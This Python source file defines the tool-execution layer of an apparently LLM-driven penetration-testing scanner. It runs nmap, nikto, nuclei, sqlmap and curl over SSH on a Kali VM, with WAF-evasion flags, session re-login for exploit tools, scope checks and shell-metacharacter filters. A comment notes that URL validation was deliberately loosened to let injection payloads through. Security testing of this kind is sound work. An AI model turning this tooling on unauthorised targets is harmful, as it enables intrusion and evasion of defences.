# AUTO-SPLIT from the former monolith agentic_pentest.py (behavior-identical).
from agenticscanner.agents._agp_common import *  # noqa: F401,F403  (shared preamble)


_ANTI_CSRF_PARAM_MARKERS = (
    "csrf", "xsrf", "_token", "user_token", "authenticity_token", "csrfmiddlewaretoken",
    "__requestverificationtoken", "antiforgery", "nonce", "__viewstate",
    "__eventvalidation", "verification", "captcha", "recaptcha",
)

def _param_is_anti_csrf(name: str) -> bool:
    n = (name or "").lower()
    return bool(n) and any(mk in n for mk in _ANTI_CSRF_PARAM_MARKERS)

def _normalize_url(u: str) -> str:
    """Collapse '/./', trailing '/.', and duplicate slashes that relative-link
    resolution leaves behind (e.g. ``/vulnerabilities/fi/.?page=include.php``).
    Those bogus endpoints wasted a whole live scan: the LLM hammered the malformed
    URL 59× and dedup missed the variants. Normalising at every KB write keeps one
    clean endpoint so dedup works and tools hit the real path."""
    if not u or "://" not in u:
        # still collapse a bare path
        pass
    try:
        m = re.match(r'^([a-zA-Z][\w+.\-]*://[^/]+)(.*)$', u)
        head, rest = (m.group(1), m.group(2)) if m else ("", u)
        if "?" in rest:
            path, q = rest.split("?", 1)
            q = "?" + q
        else:
            path, q = rest, ""
        while "/./" in path:
            path = path.replace("/./", "/")
        while path.endswith("/."):
            path = path[:-1]
        path = re.sub(r'/{2,}', '/', path)
        return head + path + q
    except Exception:
        return u

class ToolExecutor:
    """Executes pentesting tools on remote Kali VM via SSH."""

    # Regex matching shell metacharacters that could enable command injection
    _SHELL_METACHARS = re.compile(r'[;|`$&\(\)\{\}\[\]<>]')
    # URL-safe variant: allows & (query param separator) and [] (IPv6 brackets)
    _URL_UNSAFE_METACHARS = re.compile(r'[;|`$\(\)\{\}<>]')

    def __init__(self):
        self._dumped_urls = getattr(self, '_dumped_urls', set())
        self._tested_targets = getattr(self, '_tested_targets', set())
        self._ensure_ssh()
        self._scope_manager: Optional[Any] = None  # Set by engine (ScopeManager)
        self._engine_ref: Optional[Any] = None     # Back-reference to AgenticPentestEngine
        self._oob_server: Optional[Any] = None     # OOBServer for blind vuln detection
        self._auth_cookies = {}     # M12: Cookie jar for authenticated scanning
        self._auth_headers = {}     # M12: Custom auth headers
        self._captcha_tokens = {}   # solved CAPTCHA tokens keyed by form field, for follow-up POSTs
        self._last_authenticated = False  # A.2: set once an automated login succeeds
        self._auth_login: dict = {}  # stored creds (url/user/pass/fields) for automatic re-login on session death
        self._session_last_checked = 0.0  # monotonic-ish stamp of the last session liveness check (throttle)
        self._session_context: dict = {}  # Captured CSRF tokens, Bearer tokens, etc.
        self._api_tool = None       # Lazy-init APISecurityTool
        self._auth_tool = None      # Lazy-init AuthAttackTool (bugfix: was unreachable dead code after a return in _waf_sqlmap_tamper, so every auth_* tool raised AttributeError)
        # Per-scan unique tag so parallel scans don't clobber each other's /tmp files on the shared Kali VM.
        self._tmp_tag = __import__("uuid").uuid4().hex[:8]
        self._http2_supported: Optional[bool] = None  # Cached HTTP/2 support detection
        # Circuit breaker for SSH/tool execution resilience
        try:
            from agenticscanner.infra.robustness import CircuitBreakerRegistry
            self._cb_registry = CircuitBreakerRegistry()
        except ImportError:
            self._cb_registry = None
        # Rate limiter for tool/scan execution throttling
        try:
            from agenticscanner.infra.rate_limiter import RateLimiter
            self._rate_limiter = RateLimiter(global_rps=10.0, max_concurrent=5)
            logger.info("[ToolExecutor] Rate limiter active")
        except ImportError:
            self._rate_limiter = None
        # ToolRegistry bridge: fallback for tools not handled by _tool_* methods
        self._tool_registry = None
        try:
            from agenticscanner.tools.registry import ToolRegistry
            self._tool_registry = ToolRegistry()
            logger.info("[ToolExecutor] ToolRegistry bridge active — %d external tools",
                        len(self._tool_registry._tool_instances))
        except Exception as e:
            logger.debug(f"[ToolExecutor] ToolRegistry not available: {e}")

    def _detect_http2(self, url: str) -> bool:
        """Detect if target supports HTTP/2. Result is cached per session."""
        if self._http2_supported is not None:
            return self._http2_supported
        try:
            out, _, _ = self._ssh(
                f"curl -s --http2 -o /dev/null -w '%{{http_version}}' {self._sanitize_shell_arg(url)} 2>/dev/null",
                timeout=10)
            self._http2_supported = out and out.strip() == "2"
        except Exception:
            self._http2_supported = False
        return self._http2_supported

    def _get_http2_flag(self, url: str = "") -> str:
        """Return --http2 flag if target supports HTTP/2, else empty string."""
        if url and self._detect_http2(url):
            return " --http2"
        if self._http2_supported:
            return " --http2"
        return ""

    def _get_waf(self):
        """Get WAFDetector from engine back-reference, or None."""
        if self._engine_ref and hasattr(self._engine_ref, '_waf'):
            return self._engine_ref._waf
        return None

    def _get_waf_curl_flags(self) -> str:
        """Get WAF evasion curl flags including header-based bypasses."""
        waf = self._get_waf()
        if not waf:
            return ""
        flags = waf.get_evasion_curl_flags()
        # Add IP-based evasion headers
        for k, v in waf.get_evasion_headers().items():
            flags += f" -H '{k}: {v}'"
        return flags

    def _waf_transform_payloads(self, payloads: list[str], attack_type: str = "xss") -> list[str]:
        """Expand payloads with WAF evasion variants when WAF is detected."""
        waf = self._get_waf()
        if not waf or not waf.status.detected:
            return payloads
        expanded = []
        seen = set()
        for p in payloads:
            if p not in seen:
                expanded.append(p)
                seen.add(p)
            try:
                variants = waf.transform_payload(p, attack_type)
                for v in variants:
                    if v not in seen:
                        expanded.append(v)
                        seen.add(v)
            except Exception:
                pass
        return expanded

    def _waf_sqlmap_tamper(self) -> str:
        """Get WAF-specific sqlmap tamper scripts."""
        waf = self._get_waf()
        if not waf or not waf.status.detected:
            return ""
        try:
            return waf.get_sqlmap_tamper() or ""
        except Exception:
            return ""

    # ── Lazy tool accessors ──

    def _get_api_tool(self):
        """Lazy-init APISecurityTool (may not be available)."""
        if self._api_tool is None and APISecurityTool:
            self._api_tool = APISecurityTool()
        return self._api_tool

    def _get_auth_tool(self):
        """Lazy-init AuthAttackTool (may not be available)."""
        if self._auth_tool is None and AuthAttackTool:
            self._auth_tool = AuthAttackTool()
        return self._auth_tool

    # ── Security: URL validation & shell sanitization ──

    def _validate_url(self, url: str, require_params: bool = False) -> Optional[str]:
        """
        Strict URL validation to prevent command injection.
        Returns validated URL or None if invalid.
        """
        if not url or not isinstance(url, str):
            return None

        # Shell metachars are already neutralized downstream by _sanitize_shell_arg (single-quoting), so
        # rejecting them wholesale only blocked legitimate injection payloads (`;` `|` `$( )` `<` `>`) in
        # the path/query — killing manual exploitation. Only guard the NETLOC (host:port): a metachar
        # THERE signals a malformed/suspicious host, while one in the path/query is a normal PoC payload.
        try:
            _netloc = urlparse(url if "://" in url else "http://" + url).netloc
        except Exception:
            _netloc = url
        if self._URL_UNSAFE_METACHARS.search(_netloc):
            logger.warning(f"[Security] Shell metachar in URL host: {url[:80]}...")
            return None

        try:
            parsed = urlparse(url)

            # Scheme check
            if parsed.scheme not in ('http', 'https', ''):
                logger.warning(f"[Security] Invalid scheme: {parsed.scheme}")
                return None

            # For scheme-less URLs, only allow domain-like strings
            if not parsed.scheme and not parsed.netloc:
                # Could be just a hostname like "testphp.vulnweb.com"
                if re.match(r'^[a-zA-Z0-9._:-]+(/[a-zA-Z0-9_./-]*)?$', url):
                    return url
                logger.warning(f"[Security] Invalid URL format: {url[:80]}")
                return None

            # Netloc check — allow hostname:port, IPv4, IPv6 brackets
            if parsed.netloc:
                host = parsed.hostname or ""
                if not re.match(r'^[a-zA-Z0-9.\-:\[\]]+$', parsed.netloc):
                    logger.warning(f"[Security] Invalid netloc: {parsed.netloc}")
                    return None

            # Port range check
            if parsed.port and (parsed.port < 1 or parsed.port > 65535):
                return None

            # Optional: require query params for certain tools (sqlmap_url)
            if require_params and '?' not in url:
                logger.warning(f"[Security] URL missing query params: {url[:80]}")
                return None

            return url

        except Exception as e:
            logger.error(f"[Security] URL validation error: {e}")
            return None

    def _validate_target(self, target: str) -> Optional[str]:
        """Validate a target string (hostname/IP/URL) for safe shell use."""
        if not target or not isinstance(target, str):
            return None
        if "://" in target:
            return self._validate_url(target)
        # Reject shell metacharacters
        if self._SHELL_METACHARS.search(target):
            logger.warning(f"[Security] Shell metachar detected in target: {target[:80]}...")
            return None
        # Allow: hostnames, IPs, URLs
        if re.match(r'^[a-zA-Z0-9._:/@\-?=&%#+~]+$', target):
            return target
        logger.warning(f"[Security] Invalid target format: {target[:80]}")
        return None

    def _sanitize_shell_arg(self, arg: str) -> str:
        """Escape shell arguments for safe inclusion in commands."""
        if not arg:
            return "''"
        # Use single quotes and escape inner single quotes
        return "'" + arg.replace("'", "'\\''") + "'"

    def _ensure_ssh(self):
        # Configuration is local and side-effect free; initialize it before use.
        if not ssh_executor.is_configured:
            ssh_cfg = SSHConfig(
                enabled=config.ssh.enabled, host=config.ssh.host,
                port=config.ssh.port, username=config.ssh.username,
                password=config.ssh.password, key_file=config.ssh.key_file,
                timeout=config.ssh.timeout,
                runner_profile=config.ssh.runner_profile,
            )
            ssh_executor.configure(ssh_cfg)
        # Legacy mode may open the SSH transport during initialization.
        ssh_executor.connect()

    def _check_scope(self, args: dict) -> Optional[str]:
        """C10: Check if target URL is in scope. Returns error string if out of scope."""
        if not self._scope_manager:
            return None
        target = args.get("url", args.get("target", ""))
        if not target:
            return None
        if not self._scope_manager.is_in_scope(target):
            return f"BLOCKED: {target} is OUT OF SCOPE. Only test in-scope targets."
        return None

    def _get_cookie_flag(self) -> str:
        """M12: Build cookie string for curl commands."""
        if not self._auth_cookies:
            return ""
        cookies = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        return f" -b '{cookies}'"

    def _get_auth_header_flags(self) -> str:
        """M12: Build auth header flags for curl."""
        if not self._auth_headers:
            return ""
        flags = ""
        for k, v in self._auth_headers.items():
            flags += f" -H '{k}: {v}'"
        return flags

    def _get_sqlmap_auth_flags(self) -> str:
        """Canonical name used by callers/tests; delegates to _sqlmap_auth_flags."""
        return self._sqlmap_auth_flags()

    def _sqlmap_auth_flags(self) -> str:
        """--cookie / -H flags carrying the captured session so sqlmap tests the AUTHENTICATED app.
        DVWA (and most real targets) 302 to the login page without a session cookie, so sqlmap sees a
        stable non-injectable redirect and reports 'not injectable' / dumps nothing — this is why the
        SQLi the deterministic scanner CONFIRMED could not be dumped."""
        flags = ""
        if self._auth_cookies:
            ck = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
            flags += f" --cookie={self._sanitize_shell_arg(ck)}"
        for k, v in (self._auth_headers or {}).items():
            flags += f" -H {self._sanitize_shell_arg(f'{k}: {v}')}"
        return flags

    _QP_TOOLS = {"sqlmap_url", "sqlmap_dump", "sqli_probe", "xss_test", "lfi_test", "ssti_test",
                 "open_redirect_test", "ssrf_test", "idor_test", "crlf_test", "commix_test",
                 "dalfox_xss", "xxe_test", "deserialization_test"}

    # Heavy / long-running exploitation tools that MUST hit the AUTHENTICATED app. If the session has
    # silently died (expired, or the app logged us out) they otherwise waste minutes against a login
    # redirect and report "not injectable" — the exact DVWA miss the local bench surfaced. execute()
    # revalidates (and re-logs-in) the session right before any of these when a cookie jar is set.
    _HEAVY_AUTH_TOOLS = _QP_TOOLS | {"sqlmap_forms", "sqlmap_post"}

    # A URL a server redirects an UNAUTHENTICATED request to — the login/sign-in page.
    _LOGIN_REDIRECT_RE = re.compile(r"(?i)(?:log[-_]?in|sign[-_]?in|logon|/sso|/auth\b|/account/login)")

    def _session_alive(self, url: str) -> Optional[bool]:
        """Recheck the declared protected page; generic HTTP 200 is inconclusive."""
        from agenticscanner.infra.auth_verification import (
            validate_login_verification, evaluate_login_verification, parse_raw_http_response,
        )
        stored = getattr(self, "_auth_login", {}) or {}
        try:
            config = validate_login_verification(stored.get("url", ""), stored.get("verify_url", ""),
                                                stored.get("success_marker", ""), stored.get("role", "user"))
        except ValueError:
            config = None
        target = config["verify_url"] if config else url
        if not target or self._check_scope({"url": target}):
            return None
        def probe(auth):
            out, error, code = self._curl(target, follow=False, include_response_headers=True, head=False,
                use_auth=auth, use_waf=False, use_stealth=True, timeout=10)
            result = parse_raw_http_response(out or "", exit_code=code, error=error or "")
            result["url"] = target
            return result
        authenticated = probe(True)
        if authenticated["error"]:
            return None
        if not config:
            if authenticated["status"] in {401, 403}:
                return False
            location = authenticated["headers"].get("location", "")
            if 300 <= authenticated["status"] < 400 and self._LOGIN_REDIRECT_RE.search(location):
                return False
            return None
        anonymous = probe(False)
        proof = evaluate_login_verification(config, anonymous, authenticated)
        self._last_login_verification = proof
        return True if proof["verified"] else None if anonymous["error"] else False

    def _relogin(self) -> tuple[bool, str]:
        """Re-establish the session using stored credentials (if any). Reuses the robust _tool_login
        path (CSRF-aware, verifies success) so a stale session is transparently refreshed mid-scan."""
        creds = self._auth_login or {}
        if not creds.get("url"):
            return False, ""
        try:
            ok, msg = self._tool_login({**creds, "recrawl": "false"})
            return bool(ok), msg
        except Exception as e:
            return False, f"re-login error: {e}"

    def _ensure_session(self, url: str) -> str:
        """Guard run before a heavy exploit tool: if an auth session is configured, make sure it is
        still alive; if it died, re-login with stored creds. Returns a note to prepend to the tool's
        output (empty when nothing needed doing). Throttled to at most one live check per 30s."""
        if not self._auth_cookies:
            return ""                 # unauthenticated scan — nothing to guard
        import time as _t
        now = _t.monotonic()
        if self._last_authenticated and (now - self._session_last_checked) < 30:
            return ""                 # recently verified — skip the extra round-trip
        alive = self._session_alive(url)
        self._session_last_checked = now
        if alive is True:
            self._last_authenticated = True
            return ""
        if alive is None:
            self._last_authenticated = False
            return ""                 # inconclusive — don't disrupt the scan
        # alive is False → the session was bounced to login. Try to re-establish it.
        self._last_authenticated = False
        ok, _msg = self._relogin()
        if ok:
            self._last_authenticated = True
            self._session_last_checked = _t.monotonic()
            return "[session] stale session detected (302->login) — re-logged in before this test.\n"
        return ("[session] WARNING: the authenticated session is DEAD (server redirects to login) and "
                "could not be refreshed (no stored credentials — scan was launched with --cookies). The "
                "result below is likely UNAUTHENTICATED. Re-run with the login/login_and_scan tool, or "
                "supply a fresh cookie, so exploit tools test the authenticated app.\n")

    def _normalize_args(self, tool_name: str, args: dict) -> dict:
        """Normalize the LLM's arg-key variations to what tools expect. The small models freely use
        param_name/param_value/data/target instead of param/url, which caused 'URL missing query
        params' misfires and wasted whole iterations in the overnight log. Non-destructive (copy)."""
        if not isinstance(args, dict):
            return args
        a = dict(args)
        if "param" not in a:
            for alt in ("param_name", "parameter", "paramName", "field", "param_key"):
                if a.get(alt):
                    a["param"] = a[alt]
                    break
        # QUERY-PARAM tools need ?param=value in the URL. If the model gave a param but a param-less
        # URL, splice it in so the tool actually has something to test (instead of erroring out).
        url = a.get("url") or a.get("target") or ""
        if tool_name in self._QP_TOOLS and isinstance(url, str) and url and "?" not in url:
            pname = a.get("param")
            if pname and re.match(r"^[\w.\[\]-]{1,64}$", str(pname)):
                import urllib.parse as _up
                pval = a.get("param_value") or a.get("value") or a.get("payload") or "1"
                a["url"] = f"{url}?{pname}={_up.quote(str(pval), safe='')}"
        return a

    def execute(self, tool_name: str, args: dict) -> tuple[bool, str]:
        try:
            args = self._normalize_args(tool_name, args)
            scope_err = self._check_scope(args)
            if scope_err:
                return False, scope_err

            # Preserve input validation independently of tool dispatch.
            for key in ("url", "target"):
                val = args.get(key, "")
                if val and isinstance(val, str):
                    is_url = val.startswith(("http://", "https://"))
                    check_re = self._URL_UNSAFE_METACHARS if (key == "url" or is_url) else self._SHELL_METACHARS
                    if check_re.search(val):
                        logger.warning(f"[Security] Shell metachar in {key}: {val[:80]}")
                        return False, f"ERROR: Dangerous characters in {key} rejected by security validator"

            handler = getattr(self, f"_tool_{tool_name}", None)
            if handler is None:
                result = self._execute_via_registry(tool_name, args)
                if result is not None:
                    return result
                return False, f"Unknown tool: {tool_name}"

            # Refresh a stale authenticated session before heavy exploit tools.
            sess_note = ""
            if tool_name in self._HEAVY_AUTH_TOOLS and self._auth_cookies:
                try:
                    sess_note = self._ensure_session(args.get("url") or args.get("target") or "")
                except Exception as session_error:
                    logger.debug("[session guard] %s: %s", tool_name, session_error)
            success, output = handler(args)
            output = re.sub(r'\x1b\[[0-9;]*m', '', output)
            if sess_note:
                output = sess_note + output
            return success, output
        except Exception as e:
            import traceback
            details = traceback.format_exc()
            location = next((line.strip() for line in reversed(details.splitlines())
                             if line.strip().startswith("File ")), "")
            logger.error("[tool:%s] CRASHED %s: %s | args=%s\n%s",
                         tool_name, type(e).__name__, e, str(args)[:200], details)
            return (False, f"Error in tool '{tool_name}': {type(e).__name__}: {e}"
                    + (f"  [{location}]" if location else ""))
    def _execute_via_registry(self, tool_name: str, args: dict) -> Optional[tuple[bool, str]]:
        """Bridge to ToolRegistry: execute tools from tools/ directory as fallback."""
        if not self._tool_registry:
            return None
        # Check if tool exists in registry
        instance = self._tool_registry._tool_instances.get(tool_name)
        if instance is None:
            return None
        if not instance.is_available:
            return False, f"Tool '{tool_name}' found in registry but not available on system"
        try:
            # Map common arg names to what BaseTool methods expect
            target = args.get("target", args.get("url", ""))
            # Dispatch to the appropriate method based on tool capabilities
            if hasattr(instance, 'scan') and callable(getattr(instance, 'scan')):
                result = instance.scan(target)
            elif hasattr(instance, 'run') and callable(getattr(instance, 'run')):
                result = instance.run(**args)
            elif hasattr(instance, 'quick_scan') and callable(getattr(instance, 'quick_scan')):
                result = instance.quick_scan(target)
            else:
                return False, f"Tool '{tool_name}' has no known execution method"
            # Convert ToolResult to (bool, str) tuple
            output = result.summary() if hasattr(result, 'summary') else str(result)
            success = result.success if hasattr(result, 'success') else bool(result)
            output = re.sub(r'\x1b\[[0-9;]*m', '', output)
            return success, self._truncate(output)
        except Exception as e:
            logger.error("[ToolRegistry] %s executing %s: %s | args=%s", type(e).__name__, tool_name, e, str(args)[:200], exc_info=True)
            return False, f"Registry tool error in '{tool_name}': {type(e).__name__}: {e}"

    def _ssh(self, cmd: str, timeout: int = 300) -> tuple[str, str, int]:
        """Execute SSH command with circuit breaker, rate limiting and retry logic."""
        # FAST-FAIL: a startup probe already found the Kali VM unreachable → return immediately so
        # SSH-dependent tools don't each burn ~30s of connect retries (which stalled whole scans for
        # minutes when the VM was down). web_audit-local + the local-HTTP exploitation fallback carry on.
        if getattr(self, "_kali_unreachable", False):
            return "", "Kali host unreachable (startup probe) — SSH tools disabled this scan", 1
        # Circuit breaker check: skip SSH if too many recent failures
        if self._cb_registry:
            cb = self._cb_registry.get("ssh", failure_threshold=10, recovery_timeout=30.0)
            if not cb.can_execute():
                return "", "SSH circuit breaker OPEN — too many recent failures, waiting for recovery", 1

        # Rate limiting: throttle tool execution to avoid overwhelming target
        target_host = ""
        if self._engine_ref:
            target_host = getattr(self._engine_ref, 'target', '')
        if self._rate_limiter and target_host:
            if not self._rate_limiter.acquire(target_host, timeout=30.0):
                return "", "Rate limiter timeout — too many concurrent requests", 1

        last_err = ""
        try:
            for attempt in range(3):
                try:
                    out, err, code = ssh_executor.execute(cmd, timeout=timeout)
                    if self._cb_registry:
                        self._cb_registry.get("ssh").record_success()
                    if self._rate_limiter and target_host:
                        # Check for WAF/rate-limit indicators in output
                        combined = (out + err).lower()
                        if "429" in combined or "rate limit" in combined:
                            self._rate_limiter.report_rate_limit(target_host)
                        elif "403" in combined and ("blocked" in combined or "waf" in combined):
                            self._rate_limiter.report_waf_block(target_host)
                        else:
                            self._rate_limiter.report_success(target_host)
                    return out, err, code
                except Exception as e:
                    last_err = str(e)
                    logger.warning(f"[SSH] Attempt {attempt+1}/3 failed: {e}")
                    if self._cb_registry:
                        self._cb_registry.get("ssh").record_failure()
                    if attempt < 2:
                        # Exponential backoff: 2s, 4s
                        import time as _t
                        _t.sleep(2 ** (attempt + 1))
                        # Try reconnecting
                        try:
                            ssh_executor.connect()
                        except Exception:
                            pass
            return "", f"SSH failed after 3 attempts: {last_err}", 1
        finally:
            if self._rate_limiter and target_host:
                self._rate_limiter.release(target_host)

    def _truncate(self, text: str, limit: int = 6000) -> str:
        if len(text) <= limit:
            return text
        # Head + TAIL: security-tool output (sqlmap, nuclei, nikto) prints the
        # banner/progress first but the ACTUAL result — the injection-points table,
        # the dumped rows, the confirmation line — comes LAST. Head-only truncation
        # was discarding exactly the useful part (that's why sqlmap results looked
        # cut off mid-line and never reached the parser/AI). Keep both ends,
        # weighted toward the tail where the findings live.
        head = limit // 3
        tail = limit - head
        return (text[:head]
                + f"\n...[TRUNCATED {len(text) - limit} chars from the middle]...\n"
                + text[-tail:])

    # -- Recon --
    def _tool_nmap_scan(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or args.get("host") or "")
        if not target:
            return False, "ERROR: Invalid or dangerous target rejected by security validator"
        # Extract hostname from URL for nmap (nmap doesn't handle http:// URLs well)
        parsed = urlparse(target)
        if parsed.hostname:
            target = parsed.hostname
        nmap_args = args.get("args", "-sV -sC --top-ports 1000 -T4")
        # Sanitize nmap_args — only allow safe flag characters
        if self._SHELL_METACHARS.search(nmap_args):
            nmap_args = "-sV -sC --top-ports 1000 -T4"  # Fallback to safe defaults
        # IPv6 support: add -6 flag if target is IPv6 address or user requests it
        ipv6_flag = ""
        if args.get("ipv6") or ":" in target:
            ipv6_flag = " -6"
        out, err, code = self._ssh(f"nmap{ipv6_flag} {nmap_args} {self._sanitize_shell_arg(target)}",
                                   timeout=int(os.getenv("KALI_HEAVY_TOOL_TIMEOUT_S", "300")))
        return code == 0 or bool(out), self._truncate(out or err)

    def _tool_whatweb(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        out, err, code = self._ssh(f"whatweb -a 3 -v {self._sanitize_shell_arg(target)}", timeout=120)
        return code == 0, self._truncate(out or err)

    def _tool_curl_get(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        auth = self._get_cookie_flag() + self._get_auth_header_flags()
        out, err, code = self._ssh(f"curl -s -i -L{auth} {self._sanitize_shell_arg(url)}", timeout=30)
        return True, self._truncate(out or err)

    def _tool_curl_post(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        data = args.get("data", "")
        ct = args.get("content_type", "application/x-www-form-urlencoded")
        # Sanitize content-type (only allow safe chars)
        ct = re.sub(r'[^a-zA-Z0-9/\-+.; =]', '', ct)
        # Close the CAPTCHA loop: auto-include any solved token in a form POST so a
        # solve_captcha -> submit flow actually clears the challenge (urlencoded bodies only,
        # and only when the field isn't already supplied by the caller).
        if getattr(self, "_captcha_tokens", None) and "urlencoded" in ct:
            for _field, _tok in self._captcha_tokens.items():
                if _field not in data:
                    data = (data + "&" if data else "") + f"{_field}={_tok}"
        out, err, code = self._curl(url, method="POST", data=data,
                                    headers={"Content-Type": ct}, timeout=30)
        return code == 0, self._truncate(out or err)

    # -- A.2: Authenticated scanning --

    def _extract_csrf(self, html: str) -> tuple[str, str]:
        """Extract a CSRF/anti-forgery token from a login page (ASP.NET __RequestVerificationToken/
        __VIEWSTATE, Django csrfmiddlewaretoken, Rails authenticity_token, generic csrf/_token/xsrf)."""
        pat = re.compile(
            r'<input[^>]+name=["\']([^"\']*(?:csrf|token|__viewstate|__eventvalidation|authenticity|xsrf|verification)[^"\']*)["\'][^>]*value=["\']([^"\']*)["\']',
            re.I)
        m = pat.search(html or "")
        if m:
            return m.group(1), m.group(2)
        pat2 = re.compile(
            r'<input[^>]+value=["\']([^"\']*)["\'][^>]*name=["\']([^"\']*(?:csrf|token|authenticity|xsrf|verification)[^"\']*)["\']',
            re.I)
        m2 = pat2.search(html or "")
        if m2:
            return m2.group(2), m2.group(1)
        return "", ""

    def _load_cookie_jar(self, jar_txt: str) -> dict:
        """Parse a Netscape cookie jar (curl -c format) into {name: value}."""
        cookies = {}
        for line in (jar_txt or "").splitlines():
            line = line.rstrip("\n")
            if line.startswith("#") and not line.startswith("#HttpOnly_"):
                continue
            line = line.replace("#HttpOnly_", "")
            fields = line.split("\t")
            if len(fields) >= 7 and fields[5] and fields[6]:
                cookies[fields[5]] = fields[6]
        return cookies

    def _tool_wafw00f(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        out, err, code = self._ssh(f"wafw00f {self._sanitize_shell_arg(target)} 2>/dev/null", timeout=60)
        return True, self._truncate(out or err or "wafw00f not found")

    # -- Discovery --
    def _tool_gobuster_dir(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        wl = args.get("wordlist", "/usr/share/wordlists/dirb/common.txt")
        ext = args.get("extensions", "php,html,txt,bak")
        # Sanitize wordlist path and extensions
        wl = re.sub(r'[^a-zA-Z0-9/_\-.]', '', wl)
        ext = re.sub(r'[^a-zA-Z0-9,]', '', ext)
        out, err, code = self._ssh(
            f"gobuster dir -u {self._sanitize_shell_arg(target)} -w {self._sanitize_shell_arg(wl)} -x {ext} -t 30 -q --no-error 2>/dev/null",
            timeout=int(os.getenv("KALI_HEAVY_TOOL_TIMEOUT_S", "300")))
        return True, out or err or "No results"

    def _tool_dirsearch(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        ext = args.get("extensions", "php,html,bak,js")
        ext = re.sub(r'[^a-zA-Z0-9,]', '', ext)
        t = self._sanitize_shell_arg(target)
        out, err, code = self._ssh(
            f"dirsearch -u {t} -e {ext} -t 30 --format plain -q 2>/dev/null || "
            f"python3 /opt/dirsearch/dirsearch.py -u {t} -e {ext} -t 30 -q 2>/dev/null",
            timeout=int(os.getenv("KALI_HEAVY_TOOL_TIMEOUT_S", "300")))
        return True, out or err or "dirsearch not available"

    def _tool_subfinder(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        out, err, code = self._ssh(f"subfinder -d {self._sanitize_shell_arg(target)} -silent 2>/dev/null", timeout=120)
        return True, out or err or "subfinder not available"

    def _tool_nikto_scan(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        # Run nikto with comprehensive options for bug bounty. maxtime bounded so one nikto run can't
        # eat a big slice of a paced scan (it took ~9.5min at the old 600s SSH ceiling); env-overridable.
        _nk = int(os.getenv("KALI_HEAVY_TOOL_TIMEOUT_S", "300"))
        out, err, code = self._ssh(
            f"nikto -h {self._sanitize_shell_arg(target)} -C all -Tuning 123456789abcde -maxtime {_nk}s 2>&1",
            timeout=_nk + 60)
        result = out or err
        if not result or len(result.strip()) < 20:
            result = err or "Nikto produced no output"
        return True, self._truncate(result)

    def _tool_nuclei_scan(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        sev = re.sub(r'[^a-zA-Z,]', '', args.get("severity", "critical,high,medium,low"))
        tags = re.sub(r'[^a-zA-Z0-9,\-]', '', args.get("tags", ""))
        tag_flag = f" -tags {tags}" if tags else ""
        # Single-pass nuclei scan with reasonable timeout (no retry to save time)
        out, err, code = self._ssh(
            f"nuclei -u {self._sanitize_shell_arg(target)} -severity {sev}{tag_flag} -silent -nc -timeout 5 -retries 1 2>/dev/null",
            timeout=300)
        result = out or "No vulnerabilities found by nuclei"
        return True, self._truncate(result)

    def _tool_fetch_page(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._curl(url, include_response_headers=False, timeout=30)
        raw = out or err
        # Extract important HTML comments from FULL output before truncation
        # (comments near bottom of page may contain flags/hints beyond truncation limit)
        important_comments = []
        for m in re.finditer(r'<!--(.*?)-->', raw, re.DOTALL):
            c = m.group(1).strip()
            if c and len(c) > 2 and not re.match(r'^\[if\s', c, re.I):
                if any(kw in c.lower() for kw in ['flag', 'password', 'admin', 'secret',
                                                    'debug', 'todo', 'hack', 'key',
                                                    'token', 'credential', 'hidden']):
                    important_comments.append(f"<!-- {c[:200]} -->")
        result = self._truncate(raw)
        if important_comments:
            result += "\n[IMPORTANT HTML COMMENTS from full source]:\n" + "\n".join(important_comments)
        return code == 0, result

    def _schema_sample(self, schema, defs: dict, depth: int = 0):
        """Build a minimal SCHEMA-VALID example value for an OpenAPI/Swagger schema — resolves $ref,
        allOf/oneOf/anyOf, object/array/primitive, example/default/enum/format. Bounded recursion."""
        if not isinstance(schema, dict) or depth > 6:
            return "test"
        ref = schema.get("$ref")
        if ref:
            return self._schema_sample(defs.get(ref.split("/")[-1], {}), defs, depth + 1)
        for comb in ("allOf", "oneOf", "anyOf"):
            arr = schema.get(comb)
            if isinstance(arr, list) and arr:
                merged = {}
                for s in arr:
                    v = self._schema_sample(s, defs, depth + 1)
                    if isinstance(v, dict):
                        merged.update(v)
                    else:
                        return v
                return merged or "test"
        if "example" in schema:
            return schema["example"]
        if "default" in schema:
            return schema["default"]
        if schema.get("enum"):
            return schema["enum"][0]
        t = schema.get("type")
        if t == "object" or "properties" in schema:
            out = {pn: self._schema_sample(ps, defs, depth + 1)
                   for pn, ps in (schema.get("properties") or {}).items()}
            return out or {"q": "test"}
        if t == "array":
            return [self._schema_sample(schema.get("items", {}), defs, depth + 1)]
        if t in ("integer", "number"):
            return 1
        if t == "boolean":
            return True
        fmt = schema.get("format", "")
        if fmt == "email":
            return "test@test.com"
        if fmt in ("date-time", "date"):
            return "2020-01-01T00:00:00Z"
        if fmt == "uuid":
            return "00000000-0000-0000-0000-000000000001"
        return "test"

